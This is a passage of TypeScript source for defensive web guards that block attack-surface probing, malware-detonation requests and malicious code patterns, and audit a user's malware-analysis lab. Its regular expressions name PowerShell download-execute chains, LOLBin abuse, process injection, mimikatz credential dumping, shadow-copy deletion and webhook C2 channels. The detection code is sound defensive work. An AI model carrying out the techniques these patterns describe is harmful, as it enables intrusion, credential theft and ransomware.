  exposed(/end.of.life|eol\s+(?:software|server|os)|unsupported\s+(?:version|os|software)|unpatched\s+(?:critical|server|service)/,
    "high", "end-of-life/unpatched internet-facing software",
    "Patch or retire; EOL software off the internet");
  exposed(/shadow\s+it|unknown\s+(?:server|host|service|asset)|forgotten\s+(?:server|host|service)|unmonitored\s+(?:host|server|service)/,
    "high", "shadow-IT/unknown internet-facing assets",
    "External asset inventory with owners; decommission orphans");
  exposed(/default\s+(?:password|credential)s?\s+(?:on|in\s+use)|factory\s+(?:password|credential)/,
    "critical", "default/factory credentials on exposed service",
    "Change every default; unique passwords + MFA");
  exposed(/expired\s+certificate|self.signed\s+certificate\s+(?:public|production)|certificate\s+expir\w*\s+(?:soon|unmonitored)/,
    "medium", "expired/self-signed/unmonitored public certificate",
    "Automated cert renewal + expiry monitoring");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/attack\s+surface\s+(?:management|monitoring|inventory)|external\s+(?:asset\s+)?inventory|asm\b/,
    "high", "no attack-surface management/inventory mentioned",
    "Continuous external inventory (your own ASM) with owners");
  missing(/firewall|allowlist|deny\s+by\s+default|only\s+(?:443|https)\s+(?:open|exposed)/,
    "high", "no deny-by-default firewall/allowlist mentioned",
    "Only intended ports open; everything else denied by default");
  missing(/patch|vulnerability\s+(?:scan|management)|supported\s+version/,
    "medium", "no patching/vulnerability management mentioned",
    "Patch internet-facing services first, in days for criticals");
  missing(/mfa|multi.factor|passkey|vpn/,
    "medium", "no MFA/VPN for remote/admin access mentioned",
    "VPN + MFA/passkeys for every remote/admin path");
  missing(/certificate\s+(?:monitoring|transparency|expiry)|ct\s+monitor/,
    "medium", "no certificate monitoring mentioned",
    "Monitor certs + CT logs for assets/certs you did not create");
  missing(/decommission|sunset|remove\s+(?:old|unused)|cleanup/,
    "medium", "no decommissioning/cleanup process mentioned",
    "Decommissioning checklist: DNS, certs, cloud, firewall rules");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const CENSYS_LEAK = [
  [/\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}\b[^.\n]{0,200}\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}\b/,
    "exposed host:port inventory in response"],
  [/\b(?:banner|service_name|product|version)\b\s*[:=][^.\n]{0,160}\b(?:banner|service_name|product|version)\b\s*[:=]/i,
    "service banner inventory in response"],
  [/\bautonomous_system\b[^.\n]{0,120}\bservices\b[^.\n]{0,120}\bport\b/i,
    "attack-surface index export in response"],
] as [RegExp, string][];
export function extractTargetIps(text: string): string[] {
  const found = new Set<string>();
  for (const match of String(text || "").slice(0, 262_144)
      .matchAll(/\b(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\b/g)) {
    if (match.slice(1).every((octet) => Number(octet) <= 255)) {
      found.add(createHash("sha256").update(match[0]).digest("hex").slice(0, 12));
    }
  }
  return [...found];
}
export class CensysGuard {
  private options: CensysOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, probingBlocked: 0 };
  private seen = new Map<string, { targets: Set<string>; resetAt: number }>();
  constructor(options: CensysOptions = {},
    alert: Alert = (m) => console.warn("[censys]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const text = [input.query ?? "", input.bodyText ?? ""].join("\n");
    const attack = inspectCensysPayload(text);
    const reasons = [...attack.reasons];
    let score = attack.score;
    const ua = String(input.headers?.["user-agent"] ?? "").toLowerCase();
    if (/\b(?:censys|shodan|zoomeye|binaryedge|masscan|zmap|zgrab)\b/.test(ua)) {
      score = Math.max(score, 90);
      reasons.push("attack-surface scanner user-agent");
    }
    // Target-probing cap: many distinct target IPs from one source in an
    // hour is scanning/enumeration, whatever the payload says. Targets are
    // stored only as short hashes.
    const ip = input.ip ?? "?";
    const targets = extractTargetIps(text);
    if (targets.length) {
      const now = Date.now();
      let entry = this.seen.get(ip);
      if (!entry || entry.resetAt <= now) {
        entry = { targets: new Set<string>(), resetAt: now + 3_600_000 };
        this.seen.set(ip, entry);
      }
      for (const target of targets) entry.targets.add(target);
      if (this.seen.size > 10_000) this.seen.clear();
      const cap = this.options.maxDistinctTargetsPerHour ?? 50;
      if (entry.targets.size > cap) {
        this.counts.probingBlocked++;
        score = Math.max(score, 90);
        reasons.push(`target probing (${entry.targets.size} distinct IPs/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`CENSYS GUARD blocked ${path} from ${ip} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = CENSYS_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason);
    const distinct = extractTargetIps(input.bodyText).length;
    const cap = this.options.maxServicesPerResponse ?? 20;
    if (distinct > cap) {
      reasons.push(`exposed-host inventory in response (${distinct} distinct IPs)`);
    }
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`CENSYS GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== MALWARE GUARD: safe dynamic-malware-analysis defence =====
// Dynamic malware analysis detonates a suspicious file in an isolated
// sandbox to watch what it does. Done unsafely — on a real machine, with
// network, shared folders or saved credentials — the malware escapes,
// spreads, encrypts or phones home. This layer defends your OWN site and
// gives you a SAFE analysis path: malware execution/detonation commands,
// sandbox-evasion payloads, process injection, persistence planting, C2
// beaconing and ransomware behaviour patterns are blocked in path, query,
// headers and body; executable/script uploads aimed at execution are
// quarantined by verdict (never run); responses leaking malware-sample
// inventories or C2 indicators are blocked; and an audit checks your own
// analysis-lab isolation. It NEVER executes, detonates, downloads or
// improves malware — analysis guidance is isolation-first (disposable VM,
// host-only/no network, snapshots, no shared folders/credentials, hash
// first, reputable sandbox/AV verdicts). Honest limit: pattern detection
// is not antivirus/EDR and cannot prove a file safe; keep endpoint
// protection on and treat unknown files as hostile. Military-grade *style*
// only — not a certification.
export type MalwareOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised lab/AV endpoints
  allowResponsePaths?: string[];  // genuine consented sample reports
  maxSamplesPerResponse?: number; // sample-inventory leak threshold
};
export function inspectMalwarePayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // Detonation / execution outside a safe lab.
  hit(/\b(?:detonate|execute|run|launch|open)\b[^.\n]{0,60}\b(?:malware|virus|trojan|ransomware|sample|payload|exe|dll|macro)\b[^.\n]{0,60}\b(?:on\s+(?:my|the|this)\s+(?:pc|computer|machine|laptop|server)|outside|without\s+(?:a\s+)?(?:sandbox|vm|virtual\s+machine)|directly)\b/,
    90, "unsafe malware detonation/execution request");
  hit(/\b(?:disable|turn\s+off|kill|bypass)\b[^.\n]{0,50}\b(?:antivirus|av|edr|defender|firewall|sandbox|vm\s+detection)\b[^.\n]{0,60}\b(?:run|execute|detonate|install|open)\b/,
    90, "disable-protection-then-execute request");
  // Sandbox / VM evasion.
  hit(/\b(?:sandbox|vm|virtual\s+machine|debugger)\s+(?:evasion|escape|detection\s+bypass|fingerprint\w*)\b|\b(?:evade|escape|bypass|detect)\b[^.\n]{0,50}\b(?:sandbox|virtualbox|vmware|hyper-v|debugger|analysis)\b/,
    85, "sandbox/VM evasion");
  hit(/\b(?:sleep|delay|stall)\b[^.\n]{0,50}\b(?:evade|bypass|outlast|analysis|sandbox|timeout)\b|\bcheck\s+(?:mouse|uptime|ram|cpu|recent\s+files)\b[^.\n]{0,50}\b(?:sandbox|vm|real\s+(?:user|machine))\b/,
    75, "analysis-evasion timing/environment checks");
  // Process injection / hollowing / reflective loading.
  hit(/\b(?:process\s+(?:injection|hollowing)|dll\s+injection|reflective\s+(?:dll\s+)?(?:injection|loading)|shellcode\s+injection|apc\s+injection|thread\s+hijack\w*)\b/,
    90, "process injection/hollowing");
  hit(/\b(?:virtualalloc\w*|writeprocessmemory|createremotethread|ntunmapviewofsection|setwindowshookex)\b/,
    80, "injection API usage");
  // Persistence planting.
  hit(/\b(?:persistence|persist)\b[^.\n]{0,60}\b(?:registry\s+run|run\s+key|scheduled\s+task|startup\s+folder|service\s+install|wmi\s+subscription|crontab|systemd\s+unit)\b|\b(?:reg\s+add|reg\.exe\s+add)\b[^.\n]{0,80}\\run\b/,
    85, "malware persistence planting");
  // C2 beaconing / exfiltration channels.
  hit(/\b(?:c2|command\s+and\s+control|beacon\w*|callback)\b[^.\n]{0,70}\b(?:server|channel|http|dns|telegram|discord|interval|jitter)\b/,
    85, "C2 beaconing setup");
  hit(/\b(?:dns\s+tunnel\w*|icmp\s+tunnel\w*|exfiltrat\w*)\b[^.\n]{0,70}\b(?:data|files?|credentials?|dns|http|channel)\b/,
    85, "exfiltration channel setup");
  // Ransomware behaviour.
  hit(/\b(?:ransomware|encrypt\s+(?:all\s+)?(?:files|documents|shares)|delete\s+(?:shadow\s+copies|vss|backups)|vssadmin\s+delete|bcdedit\s+\/set|ransom\s+note)\b/,
    90, "ransomware behaviour");
  // Credential theft / keylogging / stealer.
  hit(/\b(?:keylogg\w*|credential\s+(?:stealer|theft|dumping)|mimikatz|lsass\s+dump|browser\s+(?:password|cookie)\s+(?:stealer|theft|extraction)|infostealer)\b/,
    90, "credential-theft/keylogger behaviour");
  // Dropper / loader chains.
  hit(/\b(?:dropper|loader|stager|second\s+stage|payload\s+delivery)\b[^.\n]{0,70}\b(?:download|fetch|execute|inject|powershell|mshta|rundll32|regsvr32|certutil)\b/,
    85, "dropper/loader chain");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|safely|safe\s+(?:way|analysis|lab)|quarantine|isolated\s+(?:vm|lab|sandbox))\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 90) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit dynamic-analysis lab safety OF YOUR OWN setup that you hand in
// (settings summary text — never samples or credentials). Flags the
// isolation gaps malware escapes through, with a fix for each.
export function auditMalwareLab(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/(?:detonate|run|execute|analyse|analyze|test)\w*\s+(?:malware|samples?|suspicious\s+files?)\s+on\s+(?:my|the|a)?\s*(?:main|work|personal|production|real)\s+(?:pc|computer|machine|laptop|server)/,
    "critical", "malware analysed on a real/work/production machine",
    "Disposable isolated VM or reputable sandbox only — never your real machine");
  exposed(/shared\s+folders?\s+(?:enabled|on|mounted)|clipboard\s+sharing\s+(?:enabled|on)|drag\s+and\s+drop\s+(?:enabled|on)/,
    "critical", "VM shared folders/clipboard enabled (escape + spread path)",
    "Disable shared folders, clipboard and drag-and-drop in the analysis VM");
  exposed(/(?:analysis\s+)?(?:vm|machine|lab)\s+(?:on\s+the\s+)?(?:home|office|production|main)\s+(?:network|lan|wifi)|bridged\s+(?:network|adapter|mode)/,
    "critical", "analysis VM bridged onto home/office/production network",
    "Host-only or fully disconnected network; separate VLAN if network is essential");
  exposed(/saved\s+(?:passwords?|credentials?|logins?)\s+(?:in|on)\s+(?:the\s+)?(?:vm|browser|machine)|logged\s+in\s+to\s+(?:email|bank|accounts?)\s+(?:in|on)\s+(?:the\s+)?(?:vm|lab)/,
    "critical", "real credentials/accounts inside the analysis environment",
    "No real accounts, passwords, email or banking anywhere near the lab");
  exposed(/antivirus\s+(?:disabled|off|removed)\s+(?:on\s+)?(?:host|main|work)|edr\s+(?:disabled|off|removed)/,
    "high", "host antivirus/EDR disabled",
    "Host protection stays ON; only the disposable guest is unprotected, if at all");
  exposed(/no\s+(?:snapshot|backup|rollback)|snapshots?\s+(?:disabled|off|none)/,
    "high", "no VM snapshot/rollback before detonation",
    "Clean snapshot before every run; revert after, never reuse a dirty guest");
  exposed(/samples?\s+(?:stored|kept)\s+(?:on|in)\s+(?:desktop|downloads|documents|shared|cloud|dropbox|drive)/,
    "high", "malware samples stored in everyday/shared/cloud folders",
    "Quarantine vault: encrypted, password-protected archive, clearly labelled, offline");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/isolated\s+(?:vm|virtual\s+machine|lab|sandbox)|disposable\s+(?:vm|machine)|reputable\s+sandbox/,
    "high", "no isolated/disposable analysis environment mentioned",
    "Disposable VM or reputable sandbox (e.g. vendor/AV sandbox), never bare metal");
  missing(/host.only|no\s+network|network\s+(?:disabled|disconnected|isolated)|offline|air.gap/,
    "high", "no network isolation mentioned",
    "Host-only/disconnected by default; simulated services if network behaviour is needed");
  missing(/snapshot|rollback|revert/,
    "high", "no snapshot/rollback mentioned",
    "Snapshot clean state, revert after every sample");
  missing(/hash|sha-?256|virustotal|reputation\s+check|av\s+scan/,
    "medium", "no hash-first/reputation check mentioned",
    "Hash (SHA-256) and check reputation/AV before any detonation");
  missing(/quarantine|encrypted\s+archive|password.protected\s+(?:zip|archive)/,
    "medium", "no sample quarantine mentioned",
    "Samples only in encrypted, labelled quarantine archives");
  missing(/no\s+(?:shared\s+folders?|credentials?|real\s+accounts?)|shared\s+folders?\s+(?:disabled|off)/,
    "medium", "no shared-folder/credential isolation mentioned",
    "Shared folders/clipboard off; zero real credentials in the lab");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const MALWARE_LEAK = [
  [/\b(?:c2|command\s+and\s+control)\s+(?:server|domain|url|ip)\b\s*[:=]\s*\S+/i,
    "C2 indicator in response"],
  [/\b(?:malware|sample|trojan|ransomware)\b[^.\n]{0,80}\bsha-?256\b\s*[:=]?\s*[0-9a-f]{64}\b/i,
    "malware sample hash inventory in response"],
  [/\b(?:mutex|registry\s+run\s+key|persistence\s+key)\b\s*[:=]\s*\S+[^.\n]{0,160}\b(?:mutex|registry\s+run\s+key|persistence\s+key)\b\s*[:=]/i,
    "malware persistence indicators in response"],
] as [RegExp, string][];
export function extractSampleHashes(text: string): string[] {
  const found = new Set<string>();
  for (const match of String(text || "").slice(0, 262_144)
      .matchAll(/\b[0-9a-f]{64}\b/gi)) {
    found.add(match[0].toLowerCase().slice(0, 12));
  }
  return [...found];
}
export class MalwareGuard {
  private options: MalwareOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: MalwareOptions = {},
    alert: Alert = (m) => console.warn("[malware]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const attack = inspectMalwarePayload(
      [input.query ?? "", input.bodyText ?? ""].join("\n"));
    const reasons = [...attack.reasons];
    let score = attack.score;
    const ua = String(input.headers?.["user-agent"] ?? "").toLowerCase();
    if (/\b(?:cobalt\s*strike|metasploit|msfvenom|sliver|havoc|brute\s*ratel)\b/.test(ua)) {
      score = Math.max(score, 90);
      reasons.push("malware/C2 framework user-agent");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`MALWARE GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = MALWARE_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason);
    const distinct = extractSampleHashes(input.bodyText).length;
    const cap = this.options.maxSamplesPerResponse ?? 20;
    if (distinct > cap) {
      reasons.push(`sample-hash inventory in response (${distinct} distinct)`);
    }
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`MALWARE GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== STATIC GUARD: static malware code-analysis defence =====
// Static analysis inspects code WITHOUT running it: file headers, strings,
// imports, entropy, obfuscation and behaviour indicators. It is the safe
// first look at a suspicious file — but done carelessly (opening macros,
// running "deobfuscators" that execute, trusting a clean string scan) it
// still bites, and packed/encrypted code hides its strings. This layer
// defends your OWN site and gives you a safe static path: malicious code
// patterns in payloads/uploads (shellcode, encoded/obfuscated script
// chains, macro auto-run, LOLBin abuse, injection/persistence/C2 code,
// packer/anti-analysis tricks) are blocked in path, query, headers and
// body; `analyzeStaticCode()` scores code/text you hand it — indicators
// only, nothing is executed, decoded payloads are never run; responses
// leaking sample/code inventories are blocked; and an audit checks your
// own static-analysis setup. Honest limit: static indicators cannot prove
// code safe — packed, encrypted or novel malware may show few strings;
// combine hash/reputation, AV/EDR and safe dynamic analysis in isolation.
// Military-grade *style* only — not a certification.
export type StaticOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised analysis endpoints
  allowResponsePaths?: string[];  // genuine consented analysis reports
  maxSamplesPerResponse?: number;
};
// Score code/text statically. Indicators only — never executes, never
// follows URLs, never runs decoded content.
export function analyzeStaticCode(text: string):
  { score: number; verdict: "clean" | "suspicious" | "malicious-patterns";
    indicators: string[] } {
  const raw = String(text || "").slice(0, 1_048_576);
  const body = raw.toLowerCase();
  const indicators: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; indicators.push(reason); }
  };
  // Executable/script structure.
  hit(/\bmz[\x00-\x7f]{0,200}this program cannot be run in dos mode|\bpe\0\0|\.text\b[^.\n]{0,80}\.rdata\b/,
    35, "PE executable structure");
  hit(/\x7felf\b|elfclass|e_machine/, 30, "ELF executable structure");
  hit(/\b(?:autoopen|auto_open|document_open|workbook_open|autoexec)\b[^.\n]{0,120}\b(?:shell|createobject|wscript|powershell|cmd|urlmon|download)/,
    85, "macro auto-run with execution/download");
  hit(/\b(?:vba|vbscript|jscript|hta|wsh|wscript|cscript|mshta)\b[^.\n]{0,100}\b(?:shell|run|exec|createobject|activexobject|download|http)/,
    70, "script-host execution code");
  // Encoded / obfuscated payload chains.
  hit(/\b(?:powershell|pwsh)\b[^.\n]{0,80}(?:-enc\b|-encodedcommand|-e\s+[a-z0-9+/=]{40,}|frombase64string|invoke-expression|\biex\b|downloadstring|downloadfile|net\.webclient)/,
    90, "PowerShell encoded/download-execute chain");
  hit(/\b(?:eval|exec|function)\s*\(\s*(?:atob|unescape|decodeuricomponent|string\.fromcharcode|base64|hex)/,
    85, "eval of decoded content");
  hit(/(?:[a-z0-9+/]{120,}={0,2})/, 25, "long base64 blob (possible encoded payload)");
  hit(/(?:\\x[0-9a-f]{2}){16,}|(?:0x[0-9a-f]{2}\s*,\s*){16,}/, 60,
    "hex-encoded byte array (possible shellcode)");
  hit(/\b(?:xor|rc4|aes)\b[^.\n]{0,70}\b(?:decrypt|decode|key|payload|shellcode)\b[^.\n]{0,70}\b(?:execute|inject|run|virtualalloc)/,
    85, "decrypt-then-execute payload code");
  // Injection / persistence / C2 code.
  hit(/\b(?:virtualalloc\w*|writeprocessmemory|createremotethread|ntcreatethreadex|queueuserapc|setwindowshookex|reflective\s+loader|process\s+hollowing)\b/,
    85, "process-injection code/imports");
  hit(/\b(?:reg\s+add|currentversion\\run|scheduled\s+task|schtasks\s+\/create|sc\s+create|systemd|crontab)\b[^.\n]{0,100}\b(?:persist|startup|boot|logon|run)\b/,
    75, "persistence code");
  hit(/\b(?:beacon|callback|c2|command\s+and\s+control)\b[^.\n]{0,80}\b(?:http|https|dns|socket|connect|interval|jitter|user-agent)\b/,
    80, "C2/beacon code");
  hit(/\b(?:keylogg\w*|getasynckeystate|setwindowshook|credential\s+(?:steal|dump)|lsass|mimikatz|browser\s+(?:password|cookie)\s+(?:steal|extract))/,
    90, "keylogger/credential-theft code");
  hit(/\b(?:ransom|encrypt\s+(?:files|documents)|vssadmin\s+delete|shadow\s+copies|bitcoin|monero|wallet\s+address)\b/,
    80, "ransomware indicators");
  // LOLBin abuse.
  hit(/\b(?:rundll32|regsvr32|mshta|certutil|bitsadmin|installutil|msbuild|wmic|forfiles|pcalua)\b[^.\n]{0,100}\b(?:http|download|urlcache|javascript:|vbscript:|\/i:|decode|transfer)/,
    85, "LOLBin download/execute abuse");
  // Packer / anti-analysis.
  hit(/\b(?:upx|aspack|themida|vmprotect|packed\s+(?:with|by)|packer)\b|\.upx[01]\b/,
    55, "packer indicators");
  hit(/\b(?:isdebuggerpresent|checkremotedebuggerpresent|ntqueryinformationprocess|anti-?debug|anti-?vm|sandbox\s+(?:detect|evade|check)|vmware|virtualbox)\b[^.\n]{0,80}\b(?:exit|sleep|return|detect|check|evade)/,
    75, "anti-debug/anti-VM code");
  hit(/\b(?:sleep|delay)\s*\(\s*(?:[1-9]\d{5,}|\d+\s*\*\s*1000)/, 40,
    "long sleep/delay (analysis evasion)");
  // Suspicious network indicators in code (not fetched, ever).
  hit(/\bhttps?:\/\/\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(?::\d+)?\/(?:gate|panel|c2|beacon|update|payload|download)/,
    70, "hard-coded IP C2/payload URL");
  hit(/\b(?:pastebin|discord(?:app)?\.com\/api\/webhooks|api\.telegram\.org\/bot|ngrok|duckdns|no-ip)\b/,
    60, "free-hosting/webhook C2 channel");
  // Entropy hint: dense non-text bytes in a text sample.
  const nonText = (raw.match(/[^\x09\x0a\x0d\x20-\x7e]/g) ?? []).length;
  if (raw.length > 512 && nonText / raw.length > 0.3) {
    score += 35; indicators.push("high non-text byte density (packed/encrypted?)");
  }
  const capped = Math.min(score, 100);
  return { score: capped,
    verdict: capped >= 55 ? "malicious-patterns"
      : capped >= 25 ? "suspicious" : "clean",
    indicators };
}
export function inspectStaticPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const analysis = analyzeStaticCode(body);
  const reasons = [...analysis.indicators];
  let score = analysis.score;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:deobfuscate|unpack|decrypt)\b[^.\n]{0,60}\b(?:and\s+)?(?:run|execute|detonate)\b|\brun\s+(?:the\s+)?(?:deobfuscated|unpacked|decoded)\b/,
    90, "deobfuscate-then-execute request");
  hit(/\b(?:yara|capa|floss|strings|pefile|radare2|ghidra|ida|binary\s+ninja)\b[^.\n]{0,100}\b(?:bypass|evade|defeat|avoid\s+detection|undetectable|fud)\b/,
    85, "static-analysis evasion request");
  hit(/\b(?:make|build|create|write)\b[^.\n]{0,60}\b(?:undetectable|fud|fully\s+undetectable)\b[^.\n]{0,50}\b(?:malware|payload|rat|stealer|keylogger|virus)\b/,
    95, "undetectable-malware creation request");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|safely|safe\s+(?:way|analysis)|static\s+analysis\s+(?:guide|basics|defence|defense))\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 90) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit static-analysis safety OF YOUR OWN setup that you hand in (settings
// summary text — never samples). Flags the gaps, with a fix for each.
export function auditStaticAnalysis(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/open(?:ing)?\s+(?:suspicious\s+)?(?:documents?|macros?|attachments?)\s+(?:on|in)\s+(?:my|the|a)?\s*(?:main|work|personal|real)\s+(?:pc|computer|machine|office)/,
    "critical", "suspicious documents/macros opened on a real machine",
    "Static inspection in isolation; macros disabled; never open to 'have a look'");
  exposed(/macros?\s+(?:enabled|allowed|on)\s+(?:by\s+default|for\s+all|everywhere)|enable\s+all\s+macros/,
    "critical", "macros enabled by default",
    "Block macros from the internet; signed macros only, per-file exception");
  exposed(/(?:run|execute|detonate)\w*\s+(?:decoded|deobfuscated|unpacked)\s+(?:payload|code|content)/,
    "critical", "decoded/deobfuscated content executed during analysis",
    "Decode to read only — decoded payloads are never run outside isolated dynamic analysis");
  exposed(/samples?\s+(?:stored|kept|shared)\s+(?:on|in|via)\s+(?:desktop|downloads|documents|shared|cloud|dropbox|drive|email)/,
    "high", "samples stored/shared in everyday or cloud locations",
    "Encrypted quarantine vault, labelled, offline; share hashes, not samples");
  exposed(/trust(?:ing)?\s+(?:a\s+)?(?:clean|negative)\s+(?:strings?|static|scan)\s+(?:result\s+)?(?:as\s+safe|alone)|no\s+strings\s*=\s*safe/,
    "high", "clean static scan trusted as proof of safety",
    "Packed/encrypted malware hides strings — hash, AV/EDR and isolated dynamic checks too");
  exposed(/analysis\s+(?:tools?|machine|vm)\s+(?:with\s+)?(?:saved\s+)?(?:credentials?|passwords?|logged\s+in)/,
    "high", "real credentials in the analysis environment",
    "Zero real accounts/credentials anywhere near analysis");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/hash|sha-?256|reputation|virustotal|av\s+scan/,
    "high", "no hash-first/reputation check mentioned",
    "Hash (SHA-256) + reputation/AV verdict before deeper analysis");
  missing(/strings|imports|headers?|entropy|yara|capa|pefile|static\s+(?:analysis|inspection)/,
    "medium", "no static inspection (strings/imports/entropy/rules) mentioned",
    "Headers, strings, imports, entropy and YARA/capa-style rules — without executing");
  missing(/isolated|disposable|sandbox|virtual\s+machine|\bvm\b/,
    "high", "no isolated analysis environment mentioned",
    "Isolated disposable VM/sandbox for anything beyond reading");
  missing(/macro\w*\s+(?:disabled|blocked|off)|block\s+macros/,
    "medium", "no macro blocking mentioned",
    "Macros from the internet blocked by policy");
  missing(/quarantine|encrypted\s+archive|password.protected\s+(?:zip|archive)/,
    "medium", "no sample quarantine mentioned",
    "Encrypted, labelled quarantine vault for samples");
  missing(/never\s+(?:execute|run|detonate)|no\s+execution|read.only\s+analysis/,
    "medium", "no never-execute rule mentioned",
    "Static means read-only: nothing from a sample is ever run");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class StaticGuard {
  private options: StaticOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: StaticOptions = {},
    alert: Alert = (m) => console.warn("[static]", m)) {
    this.options = options; this.alert = alert;
  }
